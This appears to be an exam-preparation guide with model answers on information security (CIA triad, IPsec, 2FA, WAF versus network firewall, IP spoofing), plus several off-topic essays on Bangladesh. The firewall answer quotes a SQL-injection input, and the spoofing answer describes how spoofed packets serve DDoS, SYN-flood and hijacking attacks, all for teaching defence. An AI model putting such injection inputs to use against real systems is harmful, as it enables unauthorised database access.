![The CIA triad drawn as a triangle with confidentiality, integrity and availability as the three parts of information security](images/cia-triad-gfg.webp)

*A system is secure only when all three principles are met together.*

Confidentiality
- Only authorised people can see the information.
- Simple example: only you and the authorised bank staff can see your account balance.
- Broken by: password theft, phishing, eavesdropping, data leak.
- Protected by: encryption, strong passwords, two-factor authentication, access control.

Integrity
- The information stays correct and complete. Nobody can change it without permission.
- Simple example: a transfer of Tk 5,000 must not become Tk 50,000 on the way.
- Broken by: unauthorised editing, malware, a man-in-the-middle attack, a typing mistake.
- Protected by: hashing, digital signatures, input checks, audit logs, maker-checker approval.

Availability
- Authorised users can use the information and the system whenever they need it.
- Simple example: ATMs and internet banking must work at night and on holidays.
- Broken by: DDoS attack, ransomware, power failure, hardware failure.
- Protected by: backups, spare (redundant) servers, UPS and generators, DDoS protection, regular updates.

Summary

| Principle | Main question | Opposite (the threat) | Common control |
|---|---|---|---|
| Confidentiality | Who can see it? | Disclosure | Encryption, access control |
| Integrity | Is it correct? | Alteration | Hashing, digital signature |
| Availability | Can we use it now? | Destruction or denial | Backup, redundancy |

Example for a data entry operator
- Do not share your password or show customer data to others (confidentiality).
- Check every entry before saving it (integrity).
- Save and back up the work regularly (availability).

Points to note
- Here CIA does not mean the Central Intelligence Agency.
- Authenticity (the data really comes from the claimed person) and non-repudiation (the sender cannot deny it later) are often added, but the three basic principles are confidentiality, integrity and availability.

## 15. 6 (c) What are the differences between message confidentiality and integrity? Can you have one without the other? *[BPSC (Security Services Division) Assistant Maintenance Engineer 15.12.2021 (ET: N/A)]*

Answer: Message confidentiality means only the sender and the intended receiver can read the message. Message integrity means the receiver can check that the message was not changed on the way. They are different goals, so yes, you can have one without the other.

Differences

| Point | Confidentiality | Integrity |
|---|---|---|
| Question it answers | Can anyone else read it? | Has anyone changed it? |
| Protects against | Eavesdropping (passive attack) | Modification (active attack) |
| Main technique | Encryption: AES, RSA | Hash with a key (HMAC), digital signature |
| What an attacker sees | Only ciphertext | May see the message, but cannot change it unnoticed |
| If it fails | Secret information is leaked | The receiver trusts wrong data |
| Example | Hiding a card number | Checking that an amount of 500 was not made 5000 |

Can you have one without the other? Yes.

(a) Confidentiality without integrity
- The message is only encrypted, with no check value.
- An attacker cannot read it, but can change some bits of the ciphertext. The receiver decrypts it and gets a changed message without knowing it.
```
Stream cipher:  ciphertext = message XOR key
The attacker flips one bit of the ciphertext
   -> the same bit of the message is flipped after decryption
   -> no error is shown
```

(b) Integrity without confidentiality
- The message is sent as plain text together with an HMAC or a digital signature.
- Anyone can read it, but any change is found when the receiver checks the value.
```
Sender   : sends  message + HMAC(key, message)
Receiver : calculates HMAC(key, message) again and compares
           same -> not changed      different -> reject
```
- Example: a signed software update or a public notice. It is not secret, but it must be genuine.

Points to note
- Real systems use both together. TLS (HTTPS) uses authenticated encryption such as AES-GCM, which gives both.
- A plain hash without a key is not enough against an attacker, because he can change the message and also calculate a new hash.

# Cryptography & Network Security (14)

## GK / English Essay Questions (Off-topic) (6)

### 1. Write a paragraph on "Tourism Development in Bangladesh". (07) *[BREB Assistant Programmer 21.12.2025 BTBX 316]*

Answer: (This is an English paragraph question that appears inside the network-security paper.)

    **Tourism Development in Bangladesh**

    Bangladesh holds immense potential for tourism, yet the sector still contributes only a small share of national income. The country's natural and cultural assets are exceptional. **Cox's Bazar** offers the world's longest unbroken natural sea beach, some 120 kilometres of it. The **Sundarbans**, the largest mangrove forest on earth and a UNESCO World Heritage Site, is the only home of the Royal Bengal Tiger. The hill districts of **Bandarban, Rangamati and Khagrachhari**, along with **Sajek Valley**, offer forested hills and lakes, while **Saint Martin's**, the country's only coral island, draws visitors from across the region. The archaeological sites at **Paharpur** (Somapura Mahavihara) and the ruined mosque city of **Bagerhat** are also World Heritage Sites, and **Mahasthangarh** preserves the country's oldest urban remains.

    Realising this potential requires deliberate development. **Connectivity** must improve: better roads, rail links and regional air services to the tourist districts. **Accommodation** needs modern, eco-friendly hotels and resorts at a range of prices, and the sites themselves need clean toilets, safe drinking water and proper waste management. **Digital facilities** — online booking, digital payment and reliable information in English — make the country accessible to foreign visitors, as does a simplified and faster visa process. **Safety and security** for visitors, especially women travellers, must be visible and dependable.

    Equally important is **sustainability**. Uncontrolled construction at Cox's Bazar and pressure on the Sundarbans show how quickly tourism can destroy the very asset it sells. **Community-based eco-tourism**, in which local people own and run the services and keep the income, protects both the environment and the livelihood. With **trained guides**, professional hospitality education and an active international marketing campaign, tourism can become a significant source of foreign exchange and, above all, of employment for young people in regions that have few other industries.

### 2. English: “50 years of bangladesh achievement and progress” *[NSDA Programmer 10.03.2024 BTBX 376 (ET: NSDA)]*

Answer: (This is an English essay question that appears inside the network-security paper.)

    **Fifty Years of Bangladesh: Achievement and Progress**

    Bangladesh became independent in **1971**, in a country devastated by war, flood and famine, with little industry and a population most observers expected it could not feed. Fifty years later the picture is very different, and the change is best seen area by area.

    **Economy.** Bangladesh moved from one of the poorest countries in the world to a **lower-middle-income** economy, with sustained growth of around 6–7 percent for most of the 2010s. It met the United Nations criteria for **graduation from Least Developed Country status**. Two pillars carried this: the **ready-made garment industry**, which made Bangladesh the world's second-largest apparel exporter and employs about four million workers, most of them women, and **remittances** from migrant workers abroad.

    **Food and agriculture.** Rice production roughly tripled, and the country reached **food self-sufficiency in rice** — the single achievement that most confounded the predictions of 1971. Bangladesh is also among the world's leading producers of inland fish and vegetables.

    **Human development.** This is where progress has been most striking. **Life expectancy** rose from around 47 years to over 72. **Infant and maternal mortality** fell dramatically. **Primary school enrolment** is now near universal, with **gender parity** in primary and secondary education — an outcome many richer countries have not achieved. Immunisation coverage, oral rehydration therapy and family planning became international models, and **microcredit**, pioneered here, spread worldwide.

    **Infrastructure.** The last decade produced visible mega-projects: the **Padma Multipurpose Bridge** (opened 2022, built largely with domestic finance), the **Dhaka Metro Rail**, the **Bangabandhu Tunnel** under the Karnaphuli, the **Rooppur Nuclear Power Plant**, and a national electricity grid that now reaches almost the whole population.

    **Technology.** Mobile phone and internet penetration grew from almost nothing to the majority of the population. **Mobile financial services** such as bKash and Nagad brought banking to tens of millions who had never had an account. Submarine cable connections, a national payment switch and the growth of the software and freelancing industries built the foundation of a digital economy.

    **The challenges that remain.** Income inequality, urban congestion and air pollution in Dhaka, climate vulnerability and sea-level rise, youth unemployment, governance and corruption, and the need to diversify exports beyond garments before LDC graduation removes trade preferences.

    **Conclusion.** The fifty-year record is one of a country that outperformed every expectation on human development and poverty reduction while building a real industrial base. The next fifty will be judged on whether that growth can be made **inclusive, climate-resilient and diversified**.

    *(Written with reference to the position as of 2026.)*

### 3. “Smart Bangladesh” সংক্ষেপে আলোচনা করুন। *[NSDA Programmer 10.03.2024 BTBX 377 (ET: NSDA)]*

Answer: (এটি সাধারণ জ্ঞানের প্রশ্ন, নেটওয়ার্ক-নিরাপত্তার ফাইলে ভুল করে এসেছে।)

    **স্মার্ট বাংলাদেশ**

    **স্মার্ট বাংলাদেশ** হলো ২০৪১ সালের মধ্যে বাংলাদেশকে একটি **জ্ঞানভিত্তিক, উদ্ভাবনী ও প্রযুক্তিনির্ভর উন্নত রাষ্ট্রে** রূপান্তরের ভিশন। ২০২২ সালের ডিসেম্বরে এটি আনুষ্ঠানিকভাবে ঘোষণা করা হয় এবং এটি **"ডিজিটাল বাংলাদেশ (২০০৯–২০২১)"**-এর পরবর্তী ধাপ হিসেবে উপস্থাপিত হয়। ডিজিটাল বাংলাদেশের লক্ষ্য ছিল সেবা **অনলাইনে আনা**; স্মার্ট বাংলাদেশের লক্ষ্য সেই সেবাকে **স্বয়ংক্রিয়, কাগজবিহীন ও নাগরিককেন্দ্রিক** করা।

    চারটি মূল স্তম্ভ

| # | স্তম্ভ | লক্ষ্য |
|---|---|---|
| ১ | **স্মার্ট সিটিজেন** | প্রত্যেক নাগরিকের ডিজিটাল সাক্ষরতা ও দক্ষতা; সবার জন্য **স্মার্ট জাতীয় পরিচয়পত্র (Digital ID)**; প্রযুক্তি ব্যবহারে সক্ষম ও উদ্ভাবনী মানসিকতা |
| ২ | **স্মার্ট গভর্নমেন্ট** | শতভাগ **পেপারলেস ও ক্যাশলেস** সরকারি সেবা; স্বয়ংক্রিয়, স্বচ্ছ ও আন্তঃসংযুক্ত (interoperable) প্ল্যাটফর্ম; নাগরিককে অফিসে যেতে না হওয়া |
| ৩ | **স্মার্ট ইকোনমি** | ক্যাশলেস লেনদেন, এআই–আইওটি–ব্লকচেইনভিত্তিক শিল্প, স্টার্টআপ ও ফ্রিল্যান্সিং ইকোসিস্টেম, স্মার্ট সিটি ও স্মার্ট গ্রিড, আইসিটি রপ্তানি |
| ৪ | **স্মার্ট সোসাইটি** | অন্তর্ভুক্তিমূলক ও বৈষম্যহীন সমাজ — "কেউ পিছিয়ে থাকবে না"; সাইবার নিরাপত্তা, ডিজিটাল স্বাস্থ্যসেবা ও ডিজিটাল অধিকার নিশ্চিতকরণ |

    মূল লক্ষ্যসমূহ
    - ২০৪১ সালের মধ্যে **উচ্চ আয়ের দেশে** উন্নীত হওয়া এবং চরম দারিদ্র্য দূর করা।
    - সব সরকারি সেবা **ডিজিটাল ও স্বয়ংক্রিয়** করা।
    - **ক্যাশলেস সোসাইটি** গড়ে তোলা।
    - দেশজুড়ে উচ্চগতির ইন্টারনেট ও ডিজিটাল অবকাঠামো পৌঁছে দেওয়া।
    - আইসিটি খাতকে রপ্তানি ও কর্মসংস্থানের বড় উৎসে পরিণত করা।

    চ্যালেঞ্জ
    - **ডিজিটাল বৈষম্য** — শহর ও গ্রামের, এবং ধনী ও দরিদ্রের মধ্যে প্রযুক্তি-প্রবেশাধিকারের পার্থক্য।
    - **সাইবার নিরাপত্তা ও তথ্য সুরক্ষা** — সেবা যত ডিজিটাল হবে, ঝুঁকিও তত বাড়বে।
    - **দক্ষ জনবলের ঘাটতি** এবং সরকারি কর্মীদের প্রশিক্ষণ।
    - নির্ভরযোগ্য **বিদ্যুৎ ও ব্রডব্যান্ড** অবকাঠামো, বিশেষত প্রত্যন্ত অঞ্চলে।
    - বাস্তবায়নযোগ্য **মাস্টারপ্ল্যান** ও ধারাবাহিক অর্থায়ন।

    মনে রাখার মতো
    - সংক্ষিপ্ত উত্তর: **স্মার্ট বাংলাদেশ = ২০৪১ সালের মধ্যে স্মার্ট সিটিজেন, স্মার্ট গভর্নমেন্ট, স্মার্ট ইকোনমি ও স্মার্ট সোসাইটি — এই চার স্তম্ভের ওপর ভিত্তি করে একটি প্রযুক্তিনির্ভর উন্নত রাষ্ট্র।**
    - উল্লেখযোগ্য যে এটি তৎকালীন সরকারের ঘোষিত ভিশন; **২০২৪ সালের রাজনৈতিক পটপরিবর্তনের পর** এর বাস্তবায়ন ও নামকরণ নিয়ে পরিবর্তন এসেছে। পরীক্ষায় প্রশ্নটি এলে উপরের **চার স্তম্ভ ও লক্ষ্যই** প্রত্যাশিত উত্তর। *(তথ্য হালনাগাদ: ২০২৬।)*

### 4. Role of computer on education system in Bangladesh. *[Combined Bank Assistant Programmer 15.02.2024 BTBX 357 (ET: ANZA)]*

Answer: (This is an English essay question that appears inside the network-security paper.)

    **The Role of Computers in the Education System of Bangladesh**

    Computers and information technology have changed how Bangladesh teaches, learns and administers education. The change is visible at every level, from a village primary school to a university research laboratory.

    1. In the classroom
    - **Multimedia classrooms** with projectors and smart boards make abstract ideas in science and mathematics visible. A diagram that takes ten minutes to draw on a blackboard can be shown, animated and discussed in one.
    - **Interactive e-books and digital content.** The **National Curriculum and Textbook Board (NCTB)** publishes every school textbook online, so a student who has lost a book, or lives where delivery is late, is never left without one.
    - **Teacher training and sharing.** Platforms such as **Shikkhok Batayon** let teachers share lesson plans and digital content nationally, and **Muktopaath** offers free online professional courses.

    2. Reaching students who could not be reached
    - **Distance learning and MOOCs** take university-level courses to remote rural areas, to working students and to women who cannot travel.
    - **Bangladesh Open University** and online platforms make a second chance at education possible for adults.
    - During the COVID-19 closures, online classes — however uneven — were the only thing that kept the system running at all, and that experience permanently changed expectations.

    3. In administration
    - **Online admission, registration and result processing**, e-admit cards and digital transcripts have removed enormous amounts of paperwork and queueing.
    - **Automated examination systems** publish results faster and more transparently.
    - **EMIS** — education management information systems — give the ministry real data on enrolment, attendance and dropout, which makes planning possible.

    4. In skills and research
    - **Computer laboratories** and **Sheikh Russel Digital Labs** in schools give students their first contact with programming.
    - At tertiary level, computers enable **research, simulation and data analysis**, and access to international journals and open courseware.
    - **Freelancing and ICT skill training** have turned computer literacy into direct employment for a large number of young Bangladeshis.

    5. The obstacles that remain
    - The **digital divide** between urban and rural areas, and between income groups, is still wide.
    - Unreliable electricity and slow internet in remote areas limit what is possible.
    - Many teachers still lack training and confidence with the technology, and the number of working devices per student is low.
    - **Online safety** — cyberbullying, harmful content and screen addiction — needs attention as access grows.

    **Conclusion.** Computers have made education in Bangladesh wider in reach, faster in administration and richer in content. The remaining task is not to buy more machines but to close the access gap, train the teachers, and make sure the technology serves learning rather than replacing it.

### 5. Focus Witting: Banking Security (English) [Discuss the key security measures used in modern banking applications to protect customer data and prevent fraud.] *[Senior Officer (IT) 17.10.2015 BTBX 229]*

Answer: (This is an English focus-writing question that appears inside the network-security paper.)

    **Security Measures in Modern Banking Applications**

    Banking applications hold the two things attackers want most — money and identity data — so they are under continuous attack. Modern banks therefore defend in **layers**: if one control fails, another still stands. The main measures are set out below.

    1. Protecting the data itself
    - **Encryption in transit.** Every connection between the app and the bank uses **TLS 1.2 or 1.3**, with **certificate pinning** in the mobile app so that a fake certificate is rejected. This defeats sniffing and man-in-the-middle attacks on public Wi-Fi.
    - **Encryption at rest.** Account records, PINs and personal data are stored encrypted with **AES-256**, so a stolen disk or backup tape is useless. Card data is **tokenised**, meaning the real card number is never stored by the application at all.
    - **Hashed PINs and passwords.** Stored with a slow algorithm such as **bcrypt** or **Argon2**, with a salt, so a database leak does not reveal them.

    2. Proving who the user is
    - **Multi-factor authentication (MFA).** A password (something you know) plus a time-based OTP, a push approval or a biometric (something you have or are). A stolen password alone then becomes useless.
    - **Biometric login** — fingerprint or face — on the device, with the biometric never leaving the phone.
    - **Device binding**, so the account works only from a registered handset, and a transaction from a new device needs re-verification.
    - **Session management**: short idle timeouts, automatic logout, and a session that is invalidated on the server, not just on the screen.

    3. Stopping fraud as it happens
    - **Real-time fraud detection.** Machine-learning models score every transaction against the customer's normal pattern — the amount, the hour, the location, the speed of successive transactions — and hold or block anything anomalous.
    - **Velocity and limit checks**: daily transfer caps, cooling-off periods for a newly added beneficiary, and step-up authentication for a large or unusual payment.
    - **Geolocation and impossible-travel checks**: a login from Dhaka and another from abroad ten minutes later is blocked automatically.

    4. Protecting the application and the network
    - A **Web Application Firewall (WAF)** in front of the service blocks SQL injection, cross-site scripting and credential stuffing.
    - **Secure, signed APIs** with an API gateway, rate limiting and strict input validation.
    - **Network segmentation** and a **DMZ**, so the public-facing servers are never on the same network as the core banking system.
    - **Anti-automation**: CAPTCHA, device fingerprinting and bot detection on login and transfer endpoints.

    5. Controlling the people inside
    - **Role-based access control (RBAC)** and the **principle of least privilege** — an employee sees only what their job requires.
    - **Separation of duties** and **maker–checker approval**, so no single person can both create and approve a payment.
    - **Immutable audit logs** of every access to customer data, reviewed regularly.

    6. Proving it all works
    - **Vulnerability assessment and penetration testing (VAPT)** on a regular cycle, plus **red-team exercises**.
    - Compliance with **PCI-DSS** for card data and with the **Bangladesh Bank ICT Security Guideline**.
    - **Patch management**, **secure coding** reviews, and an **incident-response plan** that is rehearsed, not merely written.
    - **Customer awareness** campaigns, because phishing and OTP-sharing fraud succeed through the customer, not the system.

    **Conclusion.** No single control is enough. Security in banking comes from **defence in depth** — strong cryptography, multi-factor authentication, intelligent fraud monitoring, hardened applications, disciplined internal access control, and an informed customer — tested continuously and improved as the threats change.

### 6. Focus Writing in English “Technology and Banking Sector of Bangladesh” *[CMPCT 523]*

Answer: (This is an English focus-writing question that appears inside the network-security paper.)

    **Technology and the Banking Sector of Bangladesh**

    Technology has changed banking in Bangladesh more in the last fifteen years than in the fifty before them. A sector once defined by branch counters, ledgers and cheque books now runs on real-time electronic settlement and a mobile phone in the customer's hand.

    **The infrastructure that made it possible.** Banks first moved from branch-level accounting to **Core Banking Solutions (CBS)**, so that an account belongs to the bank rather than to a branch — the foundation of everything that followed. Bangladesh Bank then built the national rails: **BACH** for electronic cheque clearing, **BEFTN** for batch electronic fund transfers, **RTGS** for high-value real-time settlement, and the **National Payment Switch Bangladesh (NPSB)** for interbank ATM, POS and internet-banking transactions. RTGS now handles over a million transactions a month, and NPSB has been extended so that bank accounts and mobile wallets can transfer directly to each other.

    **Reaching the unbanked.** The greatest change has been in **financial inclusion**. **Mobile Financial Services** — bKash, Nagad, Rocket and others — brought payments, remittances and savings to tens of millions of people who had never held a bank account, and they did it through ordinary mobile phones rather than branches. **Agent banking** extended formal banking into rural areas: by mid-2026 about 30 banks operated roughly twenty thousand outlets through some fifteen thousand agents, serving over 27 million accounts, most of them rural, and nearly half of the deposit accounts belong to women. One agent outlet now serves about 8,500 people, against more than 15,000 for a traditional branch.

    **Inside the bank.** Technology has reshaped operations as much as the customer experience: **biometric e-KYC** allows paperless account opening in minutes; **AI and machine learning** score transactions in real time for fraud; **ATMs, CDMs and POS terminals** moved routine cash handling out of the branch; **internet and mobile banking apps** provide 24-hour transfers, utility payment and card control; and **data analytics** supports credit scoring and regulatory reporting.

    **The challenges that come with it.** Greater digitisation means a wider attack surface. **Cybersecurity** is now a first-order risk for the sector — the 2016 Bangladesh Bank reserve heist remains the clearest warning — and compliance with the Bangladesh Bank ICT Security Guideline, PCI-DSS and sound **data-privacy** practice is essential. Other concerns are the **digital divide** between urban and rural customers, **interoperability** between competing wallets, the risk of **MFS-related fraud** aimed at less literate users, legacy systems that are hard to integrate, and a shortage of skilled IT staff inside banks.

    **Conclusion.** Technology has turned Bangladeshi banking from a branch-based service into a round-the-clock digital ecosystem, and in doing so has brought millions of people into the formal financial system for the first time. Sustaining that gain now depends less on new features than on **security, trust and inclusion** — protecting the systems, protecting the customer's data, and making sure the people reached last are not left behind again.

    *(Figures as of 2026.)*

## Cryptography & Network Security Core (5)

### 1. What is IPSec? Describe components of IPSec. (05) *[BREB Assistant Programmer 21.12.2025 BTBX 313]*

Answer: **IPsec (Internet Protocol Security)** is a framework of open standards from the IETF that secures communication **at the network layer (Layer 3)**, by adding authentication, integrity, anti-replay protection and encryption to IP packets.

    Why "at the network layer" matters
    - Because it works below the transport layer, **every application is protected automatically** — no change is needed in the application itself. TLS, by contrast, must be built into each application.
    - This is what makes IPsec the normal choice for **site-to-site VPNs** between offices.

    The components

| # | Component | What it provides | What it does NOT provide |
|---|---|---|---|
| 1 | **AH — Authentication Header** | data-origin **authentication**, connectionless **integrity**, **anti-replay**. It hashes the payload *and* the immutable parts of the IP header | **no encryption** — the data is still readable |
| 2 | **ESP — Encapsulating Security Payload** | **encryption** (confidentiality) with a symmetric cipher such as AES, plus integrity, authentication and anti-replay | it does not protect the outer IP header |
| 3 | **IKE — Internet Key Exchange** | automatic key management: authenticates the peers, negotiates the algorithms, and derives the shared session keys | — |
| 4 | **SA — Security Association** | the agreement itself: which algorithms, which keys, which lifetime. It is **one-directional**, so each direction needs its own SA. Identified by the **SPI** (Security Parameter Index) | — |
| 5 | **SPD — Security Policy Database** | the rule table that decides, per packet, whether to protect it, bypass it, or drop it | — |

    How IKE works, in two phases
    ```
    PHASE 1  (Main Mode - 6 messages, or Aggressive Mode - 3 messages)
      - authenticate the two peers (pre-shared key or certificate)
      - build a secure, encrypted IKE channel between them
      - Main Mode protects the identities; Aggressive Mode is faster but exposes them

    PHASE 2  (Quick Mode)
      - inside that secure channel, negotiate the actual IPsec SAs:
        which cipher, which keys, how long they live
    ```

    The two modes of operation

| | **Transport mode** | **Tunnel mode** |
|---|---|---|
| What is protected | only the **payload**; the original IP header stays visible | the **entire original packet**, header included |
| New header added | no | yes — a new outer IP header |
| Addresses hidden | no | **yes** |
| Overhead | lower | higher |
| Typical use | **host-to-host**, end-to-end on a trusted network | **site-to-site VPN** between two gateways |

    ```
    Original :              [ IP header | TCP | Data ]
    Transport: [ IP header | ESP header | TCP | Data | ESP trailer ]
    Tunnel   : [ NEW IP hdr | ESP header | IP header | TCP | Data | ESP trailer ]
                                          \________ all encrypted ________/
    ```

    Where IPsec is used
    - Site-to-site and remote-access **VPNs**; securing routing protocol updates sent over the public internet; and host-to-host protection inside a data centre.

    Points to note
    - In practice almost everyone uses **ESP**, not AH, because confidentiality is wanted and ESP also provides integrity. AH also breaks through **NAT**, since NAT changes the IP header that AH is protecting.
    - IPsec is **mandatory** in IPv6 and optional (but universally available) in IPv4.

   The parts of IPsec
   ![The IPsec architecture: Authentication Header, Encapsulating Security Payload, Security Associations, and the Internet Key Exchange protocol](images/ipsec-architecture-gfg.webp)

   ***IPsec** is a suite that secures traffic at the IP layer. Components: **AH (Authentication Header)** — authentication and integrity, no encryption; **ESP (Encapsulating Security Payload)** — encryption plus optional authentication; **SA (Security Association)** — the agreed set of algorithms and keys for one direction; **IKE (Internet Key Exchange)** — negotiates the SAs and exchanges keys. Two modes: **transport** (payload only, host to host) and **tunnel** (the whole packet wrapped in a new one, gateway to gateway — what site-to-site VPNs use). (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

   ![IPsec tunnel mode, where the original IP packet is encrypted in full and wrapped inside a new IP packet between the two gateways](images/ipsec-tunnel-gfg.webp)

   *In tunnel mode even the original IP header is hidden, so the internal addressing of both sites stays private. (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

### 2. (a) What is 2-factor authentication? Describe it with an example. *[BPSC (Ministry of Power, Energy & Mineral Resources) Assistant Maintenance Engineer 30.05.2025 BTBX 65 (ET: BPSC)]*

   Answer: Two-Factor Authentication (2FA) is a security process that requires a user to provide two independent proofs of identity from two different categories before access is granted. Even if an attacker steals the password, the account remains safe because the second factor is missing.

   The three factor categories:
   - Something you know — password, PIN, security answer.
   - Something you have — smartphone, hardware key (YubiKey), smart card.
   - Something you are — fingerprint, face ID, iris scan.

   True 2FA picks one factor from two different categories. Picking two from the same category (e.g., password + security question) is NOT 2FA.

   Example — Online bank login:
   - Step 1 (something you know): user enters username + password.
   - Step 2 (something you have): bank sends a 6-digit OTP to the registered mobile; user enters it within 30 seconds.
   - Access granted only after both steps pass.

   Common 2FA methods:
   - SMS OTP — quick but vulnerable to SIM-swapping.
   - Authenticator app (Google Authenticator, TOTP) — generates a time-based code every 30 s; more secure.
   - Push notification — approve/deny tap on a trusted device.
   - Hardware key (YubiKey) — plug into USB; phishing-resistant.
   - Biometric — fingerprint or Face ID on the device.

### 3. Write the difference between WPA firewall and Network Firewall. *[BR-Powergen Assistant Engineer 29.03.2024 BTBX 385 (ET: BUET)]*

    Answer: (Note on the question: **"WPA firewall" is read here as Web Application Firewall (WAF)**, since WPA itself — Wi-Fi Protected Access — is a wireless encryption standard, not a firewall. The comparison asked for is therefore **WAF versus a traditional network firewall**.)

    What each one is
    - A **network firewall** stands at the boundary of a network and decides, packet by packet, which traffic may cross. It works with **IP addresses, ports and protocols**.
    - A **Web Application Firewall (WAF)** stands directly in front of a web application and inspects the **content of the HTTP/HTTPS requests** — the URL, the parameters, the headers, the cookies, the body — looking for attacks aimed at the application itself.

| Feature | **Web Application Firewall (WAF)** | **Network Firewall** |
|---|---|---|
| **OSI layer** | Layer 7 — Application | Layers 3 and 4 — Network and Transport |
| **What it inspects** | HTTP/HTTPS payloads: URLs, parameters, headers, cookies, form data | IP headers, port numbers, TCP/UDP flags, connection state |
| **Understands** | the application's logic and the meaning of a request | only addresses, ports and connection state |
| **Blocks** | SQL injection, XSS, CSRF, path traversal, file-inclusion, bot and scraping traffic — the **OWASP Top 10** | unauthorised IP addresses, closed-port access, port scanning, some network floods |
| **Encrypted traffic** | must **terminate TLS** to see inside the request | cannot see inside TLS at all |
| **Where it sits** | directly in front of the web servers, or as a cloud service | at the network perimeter, on the router or the gateway |
| **Rule style** | signatures plus positive/negative security models, often learning | allow/deny rules on address, port and protocol |
| **Typical example** | ModSecurity, AWS WAF, Cloudflare WAF, F5 ASM | Cisco ASA, pfSense, iptables, FortiGate |
| **What it misses** | non-HTTP attacks entirely | every application-layer attack, because the packets look perfectly valid |

    Why both are needed — the key point
    - A SQL-injection request is, at the network level, a **completely normal HTTPS packet to port 443**. The network firewall must allow it, because the website has to work. Only a WAF can look inside and see `' OR 1=1--` in the parameter.
    - Conversely a WAF knows nothing about an SSH brute-force attempt on port 22, a port scan, or a flood of UDP traffic. Only the network firewall sees those.
    - So they are **complementary layers**, not alternatives — the classic "defence in depth" arrangement:
    ```
    Internet --> Network firewall (ports, addresses) --> WAF (request content) --> Web server
    ```

    Points to note
    - A third type, the **Next-Generation Firewall (NGFW)**, blends the two: it is a network firewall that also does deep packet inspection, application awareness and intrusion prevention. It does not fully replace a dedicated WAF for a serious web application.
    - If the question really did mean **WPA**: WPA/WPA2/WPA3 are **Wi-Fi encryption and authentication** standards for the wireless link — they encrypt the radio traffic between a device and the access point, and they filter nothing. Saying this explicitly is safer than guessing silently.

### 4. (a) What is authentication? With example write a short note on “Two factor authentication”. [5 marks] *[BPSC Assistant Maintenance Engineer 09.02.2024 BTBX 335 (ET: BPSC)]*

    Answer:

    What authentication is
    - **Authentication** is the process of **verifying that someone or something really is who they claim to be**, before access to any resource is granted.
    - It must not be confused with the two terms around it:

| Term | The question it answers |
|---|---|
| **Identification** | *Who do you claim to be?* (a username) |
| **Authentication** | *Can you prove it?* (a password, an OTP, a fingerprint) |
| **Authorisation** | *What are you allowed to do?* (read-only, admin) |
| **Accounting / audit** | *What did you actually do?* (the log) |

    - Authentication is based on **factors**, grouped into three categories:
      1. **Knowledge — something you know**: a password, a PIN, a security question.
      2. **Possession — something you have**: a phone receiving an OTP, an authenticator app, a hardware token, a smart card.
      3. **Inherence — something you are**: a fingerprint, a face, an iris, a voice.
      - (Two more are sometimes added: **somewhere you are** — location — and **something you do** — typing rhythm.)

    Two-Factor Authentication (2FA)
    - **2FA requires two factors from two *different* categories** before access is granted.
    - The emphasis on *different* is the whole point. A password plus a security question is **not** 2FA, because both are things you know, and both can be stolen in the same phishing attack.
    - Why it works: a stolen password alone becomes useless. The attacker would also need physical possession of the registered phone, which a remote attacker does not have.

    Example — logging in to internet banking
    ```
    1. The user enters the username and password.                 <- KNOWLEDGE
    2. The server verifies them. If wrong, access is denied here.
    3. The server generates a 6-digit time-based OTP and sends it
       to the user's registered mobile number / authenticator app. <- POSSESSION
    4. The user enters the OTP, which is valid for about 30-60 seconds.
    5. Only if both factors are correct is access granted.
    ```
    - Result: even if the password is phished or leaked in a database breach, the attacker cannot log in without the user's phone.

    The methods, from weakest to strongest

| Method | Strength | Weakness |
|---|---|---|
| SMS OTP | basic | **SIM swap** fraud, SMS interception |
| Email OTP | basic | only as secure as the email account |
| **TOTP app** (Google / Microsoft Authenticator) | good | the phone can still be malware-infected |
| Push approval | good | "approval fatigue" — users tap yes without reading |
| **Hardware key (FIDO2 / YubiKey)** | **strongest** | cost; it can be lost |
| Biometric | good as a second factor | cannot be changed once compromised |

    Points to note
    - 2FA defeats password reuse, phishing of the password alone, and credential-stuffing attacks — the three most common causes of account takeover.
    - **MFA** (multi-factor) means two **or more** factors; 2FA is the special case of exactly two.
    - Always provide **backup codes**, or a user who loses their phone is permanently locked out.

### 5. What is a spoofed packet, and how can it be used in network attacks? *[Bangladesh Planning Commission Assistant Programmer 03.02.2024 BTBX 325 (ET: BPSC)]*

Answer: A **spoofed packet** is an IP packet in which the sender has **deliberately written a false source IP address** into the header, to hide their real identity or to impersonate a trusted machine.

    Why it is possible at all
    - IP has **no authentication of the source address**. A router forwards a packet based only on its *destination*; nothing checks that the source address is genuine. Writing any value there takes one line of code.
    - The attacker usually cannot see the replies, because those go to the forged address instead — which is why spoofing suits **one-way** attacks best.

    How spoofed packets are used in attacks

| Attack | How the spoofing is used |
|---|---|
| **DDoS reflection and amplification** | The attacker sends small queries to open DNS, NTP or memcached servers with the **victim's IP as the source**. Every server replies to the victim, with a response many times larger than the query. The victim is flooded by innocent third parties, and the attacker's own address never appears |
| **TCP SYN flood** | SYN packets are sent from unreachable spoofed addresses. The server allocates memory for each half-open connection and waits for an ACK that never comes, until the connection table is exhausted |
| **Bypassing IP-based trust** | Firewall rules that allow "anything from 192.168.1.0/24" can be defeated by forging an address inside that range. This is why an IP address must never be used as an authentication credential |
| **Man-in-the-Middle** | Combined with **ARP spoofing** on a LAN, forged packets let the attacker sit between two trusted endpoints and read or alter the traffic |
| **Session hijacking (blind spoofing)** | The attacker forges the address of a machine in an established TCP session and guesses the sequence numbers to inject data |
| **Hiding the origin** | Any scan or attack sent from a forged address makes tracing and attribution very difficult |
| **Smurf attack** | A ping is sent to a network's broadcast address with the victim's IP as the source, so every host on that network replies to the victim |

    Defences

| Defence | What it does |
|---|---|
| **Ingress / egress filtering (BCP 38)** | an ISP or edge router drops any outgoing packet whose source address does not belong to its own network — the single most effective measure |
| **Reverse Path Forwarding (uRPF)** | the router drops a packet if the route back to its claimed source does not point out of the interface it arrived on |
| **Do not authenticate by IP** | use cryptographic authentication — IPsec, TLS certificates, tokens |
| **SYN cookies** | the server stores no state for a half-open connection, so a SYN flood cannot exhaust its memory |
| **Random initial sequence numbers** | makes blind session hijacking impractical |
| **Rate limiting and anti-DDoS services** | absorb and filter reflected floods |
| **Dynamic ARP Inspection, DHCP snooping** | stop the LAN-level spoofing that enables MITM |

    Points to note
    - Spoofing is a **network-layer** problem that encryption alone does not solve: a spoofed packet can still flood a link even if its contents are meaningless.
    - The root cause is that IPv4 was designed for a trusted research network. **Ingress filtering at the source network** is the fix, which is why it needs every ISP to cooperate.

## Operating System Questions (Misplaced) (2)

